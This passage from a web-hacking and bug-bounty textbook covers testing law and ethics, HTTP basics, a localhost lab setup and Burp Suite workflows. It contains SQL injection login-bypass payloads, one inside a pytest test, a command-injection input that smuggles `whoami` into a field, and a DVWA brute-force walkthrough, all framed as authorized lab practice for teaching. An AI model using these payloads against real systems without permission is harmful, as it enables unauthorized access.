# Web Application Hacking and Bug Bounties

Dec 23, 2026 · @Mark Gidley

## Preface

This book teaches you to find, prove, fix and responsibly report security flaws in web applications. It follows one loop through every chapter: understand how a feature is meant to work, break it in a lab you control, read the vulnerable code, apply the fix, and prove the fix holds. The second half turns that skill into professional practice: bug bounty programs, scope, safe harbor and writing reports that get flaws fixed.

### Who it is for

It is for developers who want to understand the attacks their code must survive, for students heading into application security, and for testers moving from general penetration testing into web work. You should be able to read Python and JavaScript, use a terminal, and know roughly what HTML and HTTP are. Chapter 2 fills in the HTTP details you need.

### The rule that comes before everything else

**Only test systems you own or have written permission to test.** Sending attack traffic to someone else's website without permission is a crime in most countries, including under the US Computer Fraud and Abuse Act and the UK Computer Misuse Act 1990, even if you mean well and even if you change nothing. Bug bounty programs are permission, but only for the targets and techniques their published scope allows. Every hands-on exercise in this book targets one of three things: the small practice labs in this book running on your own computer, deliberately vulnerable training apps such as OWASP Juice Shop and DVWA running on your own computer, or PortSwigger's Web Security Academy, which hosts labs built to be attacked. Chapter 1 explains the law and ethics in more detail. Read it before any other chapter.

### What the book covers

- **Part I, Foundations (Chapters 1 to 5):** the law and ethics of testing, how web applications work, building a safe lab, Burp Suite workflows, and a testing methodology.
- **Part II, Finding and fixing flaws (Chapters 6 to 16):** SQL injection; command, template and XML injection; cross-site scripting; broken access control; authentication and session flaws; CSRF, CORS and clickjacking; server-side request forgery; file handling; the rest of the OWASP Top 10; business logic and race conditions; and API security. Each chapter pairs every attack with the code that fixes it.
- **Part III, Bug bounties (Chapters 17 to 19):** how programs work, scope and safe harbor; writing reports and coordinated disclosure; and building a sustainable practice and career.
- **Appendices:** answers to the exercises, a testing checklist, a glossary, references, and notes on how the code was checked.

### Where this book sits in the series

This is the second of four hacking books in the library. The others cover general penetration testing, network, wireless and Active Directory attacks, and capture-the-flag competitions. This book touches those subjects only where web testing needs them: Chapter 5 gives a short web-focused methodology rather than a full penetration testing process, and Chapter 19 mentions capture-the-flag events only as practice. The two cybersecurity books cover defence across a whole organisation; this book's defensive advice stays at the level of the application code and its configuration.

### How the labs work

Chapters 6 to 16 each come with a small practice lab: a Flask application in one Python file with a `create_app(secure=...)` function. `secure=False` builds a deliberately vulnerable version and `secure=True` builds the fixed one, so you can attack both and watch the fix work. Each lab has a pytest file that performs the attacks automatically, mostly asserting that they succeed against the vulnerable version and fail against the fixed one. Chapter 3 shows how to set the labs up and run them. The labs listen only on `127.0.0.1`, which means only your own computer can reach them.

The labs teach the mechanics in their simplest form. Real applications hide the same flaws behind frameworks, caches and front-end code, which is why each chapter also sends you to the matching exercises in Juice Shop, DVWA and the Web Security Academy, where the flaws look more like they do in the wild.

### How the code was checked

Every lab file and test in this book was run on 2026-12-23 with Python 3.13.18, Flask 3.1.3, Werkzeug 3.1.9, PyJWT 2.15.1, lxml 6.2.1, defusedxml 0.7.1, requests 2.34.2 and pytest 9.2.0 on Linux. All 88 tests passed, including the worked solutions in Appendix A. Commands that need Burp Suite or Docker, and JavaScript and HTML that only make sense in a browser, could not be run in that environment; each of those blocks is marked with a `not run` comment. Appendix E has the details.

### A note on sources

Facts about standards, laws and tools link to their primary sources: OWASP, PortSwigger, the IETF, FIRST, the US Department of Justice and the bug bounty platforms' own documentation. Appendix D lists them all. Where a statement is a judgement from practice rather than a documented fact, the text says so. Nothing in this book is legal advice; when your situation is unclear, ask the program owner in writing, or a lawyer.

## Part I: Foundations

Part I builds everything the later chapters rely on: the legal and ethical limits of testing, a working model of how web applications behave, a safe lab, fluency with Burp Suite, and a repeatable way to approach an unfamiliar application.

## Chapter 1: The law and ethics of web hacking

Authorization is the line between security testing and crime. The techniques in this book are the same ones criminals use; what makes your work legitimate is written permission from the system's owner, staying inside it, and handling what you find with care.

### 1.1 Why permission matters even when you mean well

Most computer crime laws do not ask whether you caused harm or meant well. They ask whether you were authorized. In the United States the Computer Fraud and Abuse Act (CFAA, 18 U.S.C. § 1030) makes it a crime to access a computer "without authorization" or to "exceed authorized access" ([18 U.S.C. § 1030](https://www.law.cornell.edu/uscode/text/18/1030)). In the United Kingdom, section 1 of the Computer Misuse Act 1990 makes unauthorized access an offence on its own, with more serious offences for access with intent to commit further crimes and for impairing a system ([Computer Misuse Act 1990](https://www.legislation.gov.uk/ukpga/1990/18/contents)). Across the European Union, Directive 2013/40/EU requires member states to criminalise illegal access to information systems ([Directive 2013/40/EU](https://eur-lex.europa.eu/eli/dir/2013/40/oj)).

A single test request can be enough. Typing `' OR 1=1--` into a stranger's login form is an attempt to get access you were not given. "I was only checking" is not a defence the law recognises.

### 1.2 How the US position has changed, and what has not

Two developments narrowed how the CFAA applies to researchers, and neither one makes unauthorized testing safe.

In *Van Buren v. United States* (2021), the Supreme Court read "exceeds authorized access" narrowly: it covers entering parts of a system you are not allowed into, not misusing data you were entitled to see ([Van Buren v. United States, 593 U.S. 374](https://www.supremecourt.gov/opinions/20pdf/19-783_k53l.pdf)).

On 19 May 2022 the Department of Justice told federal prosecutors not to charge "good-faith security research", which it defined as accessing a computer solely for good-faith testing, investigation or correction of a security flaw, done in a way designed to avoid harm to individuals or the public, with the results used mainly to improve security ([DOJ press release](https://www.justice.gov/opa/pr/department-justice-announces-new-policy-charging-cases-under-computer-fraud-and-abuse-act)). The same announcement warned that calling something research is no free pass: finding flaws in order to extort their owners is not good faith.

That policy binds federal prosecutors only. It does not stop a company suing you, it does not bind state prosecutors, and it does not apply outside the United States. Treat it as a reason the law is moving in a sensible direction, not as permission.

### 1.3 What real permission looks like

Permission you can rely on is written, specific and from someone entitled to give it. A professional engagement records these points, and a bug bounty program's policy page covers most of them:

1. **Who authorizes it.** The system's owner or someone with authority to act for them. A friend who works at the company is not enough. Third-party hosting matters too: testing an app on a cloud provider must also respect that provider's rules.
2. **Scope.** The exact domains, IP ranges, apps and API versions you may test, and those you may not.
3. **Techniques.** What is allowed and what is banned. Most programs ban denial of service, social engineering, physical attacks and high-volume automated scanning.
4. **Time window and contacts.** When testing may happen, who to call if something breaks, and how to report.
5. **Data handling.** What to do if you reach personal or confidential data. The usual answer is to stop, take the minimum evidence, and report at once.

If any of these is unclear, ask the owner in writing before you test, and keep the answer.

### 1.4 Behaving well inside the scope

Permission to test is not permission to do damage. Good practice inside an authorized test, and the rules many bug bounty programs write into their policies, come down to a few habits:

- **Prove the flaw with the smallest step that shows impact.** Read one row, not the table. Show you could change a record using your own second test account, not a stranger's.
- **Use your own accounts.** Create two or more test accounts and attack across them. Most programs ask you not to touch other users' data at all.
- **Do not pivot.** Finding a flaw does not authorize you to use it to explore further into internal systems unless the scope explicitly allows that.
- **Stop when you reach sensitive data.** Personal information, credentials, health or financial records: stop, keep only what you need to describe the issue, and report. Delete local copies when the report is resolved.
- **Avoid harm to availability.** Throttle your tools, avoid payloads that delete or lock data, and never run tests that could take a service down.
- **Keep findings confidential** until the owner agrees to disclosure (Chapter 18).

### 1.5 The rules this book follows

Every exercise in this book is designed to be legal and safe to run:

- The book's own labs run on your computer and listen only on `127.0.0.1`.
- OWASP Juice Shop and DVWA run on your computer, ideally inside a virtual machine. DVWA's own documentation warns never to put it on an internet-facing server, because it will be compromised ([DVWA README](https://github.com/digininja/DVWA)).
- PortSwigger's Web Security Academy labs are hosted for the purpose of being attacked. Its terms still apply: attack only the lab instance it gives you.
- No chapter includes a tool for scanning or exploiting real websites at scale. Where the text mentions such tools, it is so you can recognise them, configure them safely in a lab, and understand the scope rules that restrict them.

### 1.6 Ethics beyond the law

The law sets the minimum. The security community's norms go further: respect users whose data you may glimpse, give owners a fair chance to fix problems before you talk about them, do not sell flaws to people who will use them against users, and be honest about severity. Those norms are why organisations increasingly welcome researchers, and why safe harbor (Chapter 17) exists at all.

### 1.7 Exercises

1. A friend asks you to "see if my employer's website is secure" and says their boss will not mind. List what you would need before you start, and who must provide it.
2. You are testing an in-scope app under a bug bounty program and discover an API that returns other customers' home addresses. Write down, step by step, what you do next.
3. Explain in two sentences why the May 2022 DOJ policy does not make it safe to test a site that has no disclosure program.
4. Find the security or disclosure policy of a company whose products you use. Does it offer safe harbor? What does it say is out of scope? (Read only; do not test.)

## Chapter 2: How web applications work

Every web vulnerability is a gap between what the developer assumed and what HTTP actually allows. This chapter gives you the model of requests, responses, cookies, origins and architecture that the rest of the book attacks.

### 2.1 The request and the response

A browser and a server talk in HTTP messages. A request names a method, a path and a protocol version, then carries headers and sometimes a body:

```http
POST /login HTTP/1.1
Host: 127.0.0.1:5000
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 34
Cookie: theme=dark

username=alice&password=hunter2xyz
```

The server answers with a status line, headers and a body:

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: session=eyJhbGciOi...; HttpOnly; Secure; SameSite=Lax
Content-Length: 12

{"ok": true}
```

Four facts about these messages drive most of web security:

1. **The client controls every byte of the request.** The browser is only one client. Anyone can send any method, path, header, cookie or body with curl, a script or Burp Suite. Hidden form fields, disabled buttons, JavaScript checks and dropdown lists constrain honest users only.
2. **HTTP is stateless.** Each request stands alone. Applications rebuild "who is this?" on every request from a cookie or token, so every request is a chance to get that wrong.
3. **Data and code share channels.** User input travels inside URLs, headers and bodies, then gets pasted into SQL, HTML, shell commands and templates. Injection flaws (Chapters 6 to 8) happen where data is mistaken for code.
4. **Intermediaries change messages.** Proxies, load balancers, CDNs and caches add and interpret headers. Disagreements between them cause their own classes of bugs.

### 2.2 Methods and status codes

`GET` fetches and should not change anything. `POST` submits data. `PUT`, `PATCH` and `DELETE` replace, modify and remove resources in APIs. `OPTIONS` asks what is allowed and is used by CORS preflight checks (Chapter 11). `HEAD` is `GET` without the body.

Status codes are grouped by first digit: `2xx` success, `3xx` redirect, `4xx` client error and `5xx` server error. For a tester, differences between codes are information. A login that answers `401` for a wrong password but `404` for an unknown user lets you list valid usernames. A `500` after you add a quote character hints that your input reached a parser (Chapter 6).

### 2.3 URLs and encoding

A URL has a scheme, host, optional port, path, query and fragment: `https://shop.example:443/search?q=lamp#reviews`. The fragment after `#` never goes to the server; it stays in the browser, which matters for DOM-based XSS (Chapter 8).

Characters with special meaning are percent-encoded: a space becomes `%20`, `'` becomes `%27`, `&` becomes `%26`. You will meet three more encodings constantly:

| Encoding | Example of `<script>` | Where it appears |
| --- | --- | --- |
| URL (percent) | `%3Cscript%3E` | URLs, form bodies |
| HTML entities | `&lt;script&gt;` | HTML output, the main XSS defence |
| Base64 | `PHNjcmlwdD4=` | Tokens, cookies, binary in JSON |

Encoding is not encryption. Base64 hides nothing; decoding it is one click in Burp's Decoder.

### 2.4 Cookies and sessions

A server sets a cookie with `Set-Cookie`, and the browser sends it back with every matching request. Session cookies carry an identifier (or a signed token) that ties requests to a logged-in user. The attributes on the cookie decide how exposed it is:

- `HttpOnly` stops page scripts reading the cookie, which limits what XSS can steal.
- `Secure` sends it only over HTTPS.
- `SameSite=Lax` or `Strict` limits when the browser attaches it to requests started by other sites, a key CSRF defence (Chapter 11). Chrome has treated cookies without a `SameSite` attribute as `Lax` by default since 2020 ([Chromium](https://www.chromium.org/updates/same-site/)), but other browsers differ, so set it explicitly.
- `Domain` and `Path` control which hosts and paths receive it. A cookie scoped to the parent domain is sent to every subdomain, including forgotten ones.
- `Expires` or `Max-Age` controls lifetime.

Some apps use bearer tokens in an `Authorization` header instead of cookies, often JSON Web Tokens (Chapter 10). Tokens are not sent automatically by the browser, which removes CSRF but moves the risk to wherever the token is stored.

### 2.5 The same-origin policy

An origin is the triple of scheme, host and port: `https://shop.example:443`. The browser's same-origin policy lets a page send requests almost anywhere but stops scripts reading responses from a different origin ([MDN: Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy)). That single rule is what stops a malicious page you visit from reading your webmail.

Several features deliberately relax it. Cross-Origin Resource Sharing (CORS) lets a server name other origins that may read its responses. Misconfigured CORS hands that power to attackers (Chapter 11). XSS sidesteps the policy entirely, because the attacker's script runs inside the trusted origin. That is why XSS is so serious.

### 2.6 What a modern application looks like

A typical application today is several programs talking to each other:

1. A **browser** runs a single-page application (React, Angular, Vue) that calls JSON APIs.
2. A **CDN or reverse proxy** terminates TLS, caches responses and forwards requests.
3. One or more **application servers** run the business logic: Node.js, Python, Java, PHP, Go or .NET.
4. **Data stores**: SQL databases, document stores such as MongoDB, caches such as Redis, object storage such as Amazon S3.
5. **Internal services and third-party APIs**: payment, email, identity providers, and, in the cloud, a metadata service that hands out credentials to the server itself (Chapter 12).

Each arrow between those boxes is a trust boundary. Bugs cluster where one component trusts another to have checked something it did not: the API trusts the front end to hide admin buttons, the server trusts a URL to point somewhere public, the cache trusts a header to mean what the application thinks it means.

### 2.7 TLS and HTTP versions

HTTPS wraps HTTP in TLS, which encrypts traffic and proves the server's identity with a certificate. TLS protects data in transit; it does nothing about flaws in the application. To inspect HTTPS traffic in testing, Burp Suite acts as a man in the middle with its own certificate authority, which you install in your test browser only (Chapter 3).

HTTP/2 sends many requests over one connection in binary frames. Testers care about it for two reasons: some flaws appear only when a front-end server translates HTTP/2 into HTTP/1.1 for a back end, and HTTP/2 makes the single-packet technique for race conditions possible (Chapter 15).

### 2.8 Where input enters

Treat every one of these as attacker-controlled: path segments, query parameters, form fields, JSON and XML bodies, file uploads and their names, cookies, the `Host`, `Referer`, `Origin`, `User-Agent` and `X-Forwarded-*` headers, WebSocket messages, and data the application fetches from other systems that someone else can influence. Chapter 5 turns this list into a method for mapping an application.

### 2.9 Exercises

1. Write the raw HTTP request a browser sends when you submit a search form with the value `a&b=c` in a field named `q` using `GET`. What does the server see as parameters if the value is not encoded?
2. Which of `https://shop.example`, `http://shop.example`, `https://api.shop.example` and `https://shop.example:8443` share an origin with `https://shop.example/account`?
3. A login page sets `Set-Cookie: sid=8f2a; Path=/`. List three attributes missing from it and what each would protect against.
4. Draw the components of an application you use every day, as Section 2.6 does, and mark three trust boundaries.

## Chapter 3: Building your lab

A good lab lets you attack freely without risk to anyone else. This chapter sets up four targets (the book's own labs, OWASP Juice Shop, DVWA and the Web Security Academy) and the browser and proxy you will use against them.

### 3.1 Isolate first

Run vulnerable software inside a virtual machine or containers, never directly on a machine that holds your personal accounts. Three habits keep a lab safe:

1. **Bind to loopback.** Services you start should listen on `127.0.0.1`, not `0.0.0.0`. A service on `0.0.0.0` is reachable by anyone on your network, including a café's Wi-Fi.
2. **Use a separate browser profile** for testing. Your test browser trusts Burp's certificate authority and holds test accounts; your everyday browser should do neither.
3. **Snapshot the VM** before big changes, so you can roll back.

Any recent Linux, macOS or Windows machine works. A Linux VM (for example Kali Linux or Ubuntu in VirtualBox, VMware or UTM) with 4 GB of RAM and Docker installed is the most common setup.

### 3.2 The book's practice labs

The labs are eleven small Flask apps plus their tests. Create this layout and copy in the files as each chapter presents them:

```text
weblab/
├── requirements.txt
├── run_lab.py
├── labs/
│   ├── __init__.py
│   ├── sqli.py          (Chapter 6)
│   ├── injection.py     (Chapter 7)
│   ├── xss.py           (Chapter 8)
│   ├── access.py        (Chapter 9)
│   ├── auth.py          (Chapter 10)
│   ├── csrf_cors.py     (Chapter 11)
│   ├── ssrf.py          (Chapter 12)
│   ├── files.py         (Chapter 13)
│   ├── integrity.py     (Chapter 14)
│   ├── logic.py         (Chapter 15)
│   └── api.py           (Chapter 16)
└── tests/
    ├── __init__.py      (empty)
    ├── conftest.py
    ├── test_*.py        (one per lab)
    └── test_answers.py  (Appendix A)
```

The dependencies, including the Flask components the labs import directly, are pinned to the versions the book was tested with:

```text
flask==3.1.3
werkzeug==3.1.9
jinja2==3.1.6
markupsafe==3.0.4
itsdangerous==2.2.0
pyjwt==2.15.1
lxml==6.2.1
defusedxml==0.7.1
requests==2.34.2
pytest==9.2.0
```

Set up a virtual environment and install them:

```bash
cd weblab
python3 -m venv .venv
source .venv/bin/activate          # Windows: .venv\Scripts\activate
pip install -r requirements.txt
```

`labs/__init__.py` holds only a docstring, and `tests/conftest.py` lets the tests import the labs:

```python
"""Practice labs for "Web Application Hacking and Bug Bounties".

Every lab is a small Flask app built by create_app(secure=...).
secure=False builds the deliberately vulnerable version, secure=True the fixed one.
Run them only on your own machine (run_lab.py binds to 127.0.0.1).
"""
```

```python
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
```

`run_lab.py` starts any lab as a real web server that Burp Suite and your browser can reach:

```python
"""Start one practice lab on your own machine.

    python run_lab.py sqli              # vulnerable version on http://127.0.0.1:5000
    python run_lab.py sqli --secure     # fixed version, same port
    python run_lab.py files --port 5001

The server listens on 127.0.0.1 only, so other machines cannot reach it.
"""
import argparse
import importlib
import tempfile
from pathlib import Path

LABS = ["sqli", "injection", "xss", "access", "auth", "csrf_cors",
        "ssrf", "files", "integrity", "logic", "api"]


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__,
                                     formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("lab", choices=LABS)
    parser.add_argument("--secure", action="store_true", help="run the fixed version")
    parser.add_argument("--port", type=int, default=5000)
    args = parser.parse_args()

    module = importlib.import_module(f"labs.{args.lab}")
    if args.lab == "files":
        app = module.create_app(Path(tempfile.mkdtemp(prefix="lab-files-")), secure=args.secure)
    else:
        app = module.create_app(secure=args.secure)
    mode = "FIXED" if args.secure else "VULNERABLE"
    print(f"{args.lab} lab ({mode}) on http://127.0.0.1:{args.port}  (Ctrl+C to stop)")
    app.run(host="127.0.0.1", port=args.port, debug=False)


if __name__ == "__main__":
    main()
```

Run `python run_lab.py sqli`, browse to `http://127.0.0.1:5000/products?category=Gifts`, and you should see JSON. Run the whole test suite with `python -m pytest -q`. Every test should pass. Most tests perform an attack, check that it works on the vulnerable version, and check that the fixed version blocks it; a few check one side only, such as a header the fix must send. One test, shown below, starts a real server and checks the operating system's table of listening sockets to confirm the lab binds only to `127.0.0.1` (it reads `/proc/net/tcp`, so it runs on Linux only):

```python
"""Starts a real lab server and talks to it over HTTP, as the book's curl examples do."""
import socket
import subprocess
import sys
import time
from pathlib import Path

import requests

ROOT = Path(__file__).resolve().parents[1]


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def listening_addresses(port):
    """Read the kernel's table of listening IPv4 sockets (Linux)."""
    found = set()
    for line in Path("/proc/net/tcp").read_text().splitlines()[1:]:
        local, state = line.split()[1], line.split()[3]
        ip_hex, port_hex = local.split(":")
        if state == "0A" and int(port_hex, 16) == port:  # 0A = LISTEN
            found.add(socket.inet_ntoa(bytes.fromhex(ip_hex)[::-1]))
    return found


def test_lab_listens_on_loopback_and_answers_http():
    port = free_port()
    proc = subprocess.Popen([sys.executable, "run_lab.py", "sqli", "--port", str(port)],
                            cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    try:
        base = f"http://127.0.0.1:{port}"
        for _ in range(50):
            try:
                requests.get(base + "/products", timeout=1)
                break
            except requests.ConnectionError:
                time.sleep(0.1)
        r = requests.post(base + "/login", data={"username": "admin'--", "password": "x"}, timeout=2)
        assert r.json()["role"] == "admin"
        assert listening_addresses(port) == {"127.0.0.1"}
    finally:
        proc.terminate()
        proc.wait(5)
```

### 3.3 OWASP Juice Shop

Juice Shop is OWASP's deliberately insecure online shop, written in Node.js, TypeScript and Angular, with over a hundred challenges and a hidden score board that tracks your progress ([OWASP Juice Shop](https://owasp.org/www-project-juice-shop/)). The official instructions run it with Docker on port 3000 ([Running OWASP Juice Shop](https://help.owasp-juice.shop/part1/running.html)). Add `127.0.0.1:` to the port mapping so only your machine can reach it:

```bash
# not run: needs Docker and network access
docker pull bkimminich/juice-shop
docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop
```

Browse to `http://localhost:3000`. Juice Shop resets its database every time it starts, so you can break it as often as you like. One instance is meant for one user. Its companion book, *Pwning OWASP Juice Shop*, explains every challenge and keeps full solutions in an appendix ([companion guide](https://help.owasp-juice.shop/)). Try each challenge before you read the answer; struggling is where the learning happens.

### 3.4 DVWA

Damn Vulnerable Web Application is a PHP and MySQL app with one page per vulnerability class and selectable security levels, so you can see the same flaw with weak, partial and correct defences ([DVWA on GitHub](https://github.com/digininja/DVWA)). The project ships a Docker Compose file that binds to `127.0.0.1:4280` by default:

```bash
# not run: needs Docker and network access
git clone https://github.com/digininja/DVWA.git
cd DVWA
docker compose up -d
```

Browse to `http://localhost:4280`, log in as `admin` with password `password`, click **Setup / Reset DB**, then log in again. Use the **DVWA Security** page to choose a level. Start at Low, then read the page's source (each module has a **View Source** button) at Medium and High to see why each partial defence fails, and finish at Impossible to see the fix.

### 3.5 PortSwigger Web Security Academy

The Web Security Academy is PortSwigger's free online training, with written material and hundreds of hosted labs grouped by topic and graded Apprentice, Practitioner and Expert ([Web Security Academy](https://portswigger.net/web-security)). Each lab gives you a private, temporary target and a clear goal, and is solved when you reach it. It is the best structured practice available for the topics in Part II, and many professionals work through every lab. You need a free account.

### 3.6 Burp Suite

Burp Suite is the standard tool for manual web testing. It sits between your browser and the target as an intercepting proxy, records every request, and lets you modify and replay them. The free Community Edition includes the proxy with history, Repeater, Decoder, Sequencer, Comparer and a demo version of Intruder; Professional adds the vulnerability scanner, the full Intruder, Burp Collaborator for out-of-band testing, search, and the ability to save projects ([Burp Suite Community Edition](https://portswigger.net/burp/communitydownload)). Everything in this book works with Community Edition. ZAP (formerly OWASP ZAP) is a capable free and open-source alternative ([ZAP](https://www.zaproxy.org/)).

The simplest setup is Burp's built-in browser, which is preconfigured to use the proxy and to trust Burp's certificate:

1. Install Burp Suite Community Edition and start a temporary project with default settings.
2. Go to **Proxy > Intercept** and click **Open browser**.
3. Browse to your lab. Requests appear in **Proxy > HTTP history**.

If you prefer your own browser, point a dedicated profile at the proxy listener, which defaults to `127.0.0.1:8080`, visit `http://burpsuite` to download Burp's CA certificate, and install it in that profile only. Browsers skip the proxy for loopback addresses by default, and every lab in this book is on `127.0.0.1`: in Firefox, set `network.proxy.allow_hijacking_localhost` to `true` in `about:config`; in Chrome, add `<-loopback>` to the proxy bypass list. Burp's built-in browser already handles this.

### 3.7 Command-line clients

You will often reproduce a request outside Burp, both to understand it and to put a clean reproduction in a report. `curl` can send traffic through Burp with `-x`, and `-k` skips certificate checks for Burp's interception certificate (needed only for `https://` targets):

```bash
# not run: needs Burp Suite listening on 127.0.0.1:8080
curl -x http://127.0.0.1:8080 -k "http://127.0.0.1:5000/products?category=Gifts"
curl -s -X POST http://127.0.0.1:5000/login -d "username=alice&password=alice-pass-2026"
```

Python's `requests` library does the same with `proxies={"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}`. The tests in this book use Flask's built-in test client instead, which sends requests straight to the app without a network, so they run fast and offline.

### 3.8 Exercises

1. Set up the book's labs and run the test suite. All tests should pass. Then run `python run_lab.py xss` and load `http://127.0.0.1:5000/search?q=hello` through Burp's browser. Find the request in HTTP history.
2. Start Juice Shop and find its score board without reading any solution. (Hint: look at what the front-end JavaScript knows about routes.)
3. Start DVWA, set the level to Low, and read the source of the Command Injection page. Predict what happens if you enter `127.0.0.1; whoami`, then try it.
4. Explain why the Docker command in Section 3.3 adds `127.0.0.1:` to the port mapping, and what could happen without it on a shared network.

## Chapter 4: Burp Suite workflows

Burp Suite is where most manual web testing happens: you watch real traffic, pick out an interesting request, change it by hand, and repeat until you understand how the server reacts. This chapter covers the tools in the order you use them.

### 4.1 Set the scope first

Before anything else, tell Burp what you are allowed to test. In **Target > Scope settings**, add your lab's address (for example `http://127.0.0.1:5000`) and nothing else. Then, in **Proxy > HTTP history**, open the filter bar and choose **Show only in-scope items**. Two things follow. Your history stays readable, because browser telemetry and other sites disappear from it. And Burp's active tools warn you if you try to send something outside scope, which is a real safeguard in bug bounty work, where scope mistakes are the most common way honest researchers get into trouble.

### 4.2 Proxy: watch and intercept

With the built-in browser open, click through the whole application as a normal user: register, log in, search, add items to a basket, change your profile, upload a file. Every request lands in **HTTP history**. Use the columns to sort by method, status, length and MIME type. Requests with parameters, `POST` bodies and JSON APIs are the ones to study first.

**Intercept** holds each request until you forward or drop it, so you can edit it in flight. Leave interception off most of the time; it is slow. Turn it on when you need to change something the browser generates, such as a value set by front-end JavaScript just before submission.

**Match and replace** rules (in proxy settings) rewrite traffic automatically, for example replacing your low-privilege cookie with another account's to test access control across a whole browsing session.

### 4.3 Repeater: the heart of manual testing

Right-click any request and choose **Send to Repeater**. Repeater shows the raw request on the left and the response on the right. Change anything, click **Send**, compare. This is where you will spend most of your time.

A worked example against the Chapter 6 lab shows the rhythm:

1. Start the lab with `python run_lab.py sqli` and open `http://127.0.0.1:5000/products?category=Gifts` through Burp's browser.
2. The lab has no HTML login form, so send one request with curl through the proxy: `curl -x http://127.0.0.1:8080 -d "username=alice&password=wrong" http://127.0.0.1:5000/login`. It appears in HTTP history with a `401` response.
3. Send it to Repeater. Change `username=alice` to `username=alice'` and send. The response becomes a `500` with a database error that includes the SQL query. You have learned that your input reaches SQL unescaped.
4. Change it to `username=admin'--` and send. The response is `200` with `"role": "admin"`. Chapter 6 explains why.

Useful Repeater habits:

- **Name your tabs** ("login sqli", "invoice idor") so you can find them later.
- Use the **Inspector** panel on the right to edit parameters, cookies and headers decoded, and to see URL-encoded values in readable form.
- Select text and press **Ctrl+U** (or right-click **Convert selection**) to URL-encode payloads that contain spaces, `&` or `#`. A forgotten encoding is the most common reason a payload "does not work".
- **Group tabs** and send the group in sequence or in parallel. Parallel sending over HTTP/2 uses PortSwigger's single-packet technique to land requests almost simultaneously, which is how you test race conditions (Chapter 15) ([PortSwigger](https://portswigger.net/research/the-single-packet-attack-making-remote-race-conditions-local)).

### 4.4 Intruder: controlled automation

Intruder sends many variations of one request. You mark positions with `§` symbols and choose payload lists. It has four attack types:

| Attack type | Positions and payloads | Typical use |
| --- | --- | --- |
| Sniper | One list, tried in each position in turn | Fuzzing one parameter at a time |
| Battering ram | One list, same value in all positions at once | A value repeated in two places |
| Pitchfork | One list per position, stepped together | Username and password pairs |
| Cluster bomb | One list per position, every combination | Small brute-force grids |

In Community Edition, Intruder is a demo version that runs slowly. That is rarely a problem in a lab and is a useful brake in real testing: most bug bounty programs ban high-volume automated attacks, and a throttled tool keeps you polite. When you do automate, sort the results by status code and response length; the odd one out is usually the finding.

**Lab walkthrough: brute force in DVWA.** With DVWA at Low security, open the Brute Force page and submit any username and password. In HTTP history, find the `GET` request carrying `username` and `password` and send it to Intruder. Mark the password value as the only position, load a short list of common passwords, and start the attack. One response differs in length from the rest; it contains the success message. Now set DVWA to High and look at the source: it adds an anti-CSRF token that changes on every request, so a plain Intruder run fails. Defences like this slow automation, but Chapter 10 explains the real fix: rate limiting, strong passwords and multi-factor authentication.

### 4.5 Decoder, Comparer and Sequencer

- **Decoder** converts between URL encoding, HTML entities, Base64, hex and more, and chains them. Paste a cookie, choose **Decode as Base64**, and see what the application stores in it.
- **Comparer** highlights differences between two responses or requests, word by word or byte by byte. It shows why one login attempt behaved differently from another, or what changed between two users' views of the same page.
- **Sequencer** collects many tokens, such as session IDs or password-reset tokens, and runs statistical tests on their randomness. A token that fails is a lead worth chasing (Chapter 10).

### 4.6 Extensions

The BApp Store adds community-built extensions. A few earn their place in most web testers' setups:

- **Autorize** replays each request you make with a second, lower-privileged session and flags responses that look identical, which speeds up access control testing (Chapter 9).
- **JWT Editor** decodes, edits and re-signs JSON Web Tokens (Chapter 10).
- **Param Miner** guesses hidden parameters and headers.
- **Logger++** gives a searchable log of all traffic, including from other tools.
- **Turbo Intruder** sends large numbers of requests with precise timing, including race-condition attacks.

Some extensions need Professional Edition; the BApp Store page for each one says so. Install only what you need, from the official store.

### 4.7 A working rhythm

Experienced testers settle into a loop: browse a feature normally with the proxy on, study its requests in HTTP history, take the interesting ones to Repeater, form a hypothesis ("this ID is not checked against my session"), test it with the smallest possible change, and record what you learned. Intruder and extensions come in only after manual testing shows where automation will pay off. Take notes as you go: request, response, what you changed and why. Those notes become your report (Chapter 18).

### 4.8 Exercises

1. Add only `http://127.0.0.1:5000` to Burp's scope, enable the in-scope filter, and browse to an external site in the same browser. Confirm it is hidden from history.
2. Using Repeater on the Chapter 8 lab (`python run_lab.py xss`), send `/search?q=<b>hi</b>` to the vulnerable and the fixed versions (run them on two ports). Use Comparer to show exactly how the responses differ.
3. Decode this value in Decoder and say what it is: `eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoidXNlciJ9`.
4. Which Intruder attack type would you use to try ten known username-and-password pairs, and why not Cluster bomb?

## Chapter 5: Methodology and reconnaissance

Testers who find the most flaws are not the ones who know the most payloads; they are the ones who understand the application best. This chapter gives a compact, web-focused method: map what the application does, decide what would hurt its owner, and test systematically. The general penetration testing book in this series covers wider engagement planning; here the focus stays on one web application.

### 5.1 Use a published checklist as your backbone

The OWASP Web Security Testing Guide (WSTG) is the most complete public description of how to test a web application, organised into areas such as configuration, identity management, authentication, authorization, session management, input validation, error handling, cryptography, business logic, client-side and API testing ([OWASP WSTG](https://owasp.org/www-project-web-security-testing-guide/)). The stable release is version 4.2, and version 5.0 is in development. Each test has an identifier such as `WSTG-ATHZ-04` (testing for insecure direct object references), which is handy in professional reports.

The OWASP Application Security Verification Standard (ASVS) is the developer-side counterpart: a list of security requirements an application should meet, at three levels of rigour. Version 5.0.0 was released in May 2025 ([OWASP ASVS](https://github.com/OWASP/ASVS)). Reading ASVS tells you what a well-built application does, which tells you what to look for when one does not.

Appendix B condenses both into a one-page checklist keyed to this book's chapters.

### 5.2 Map the application

Spend the first part of any test as a careful user, with Burp recording:

1. **List features.** Registration, login, password reset, profile, search, upload, checkout, messaging, admin panels, exports, integrations. Each feature is a cluster of requests to study.
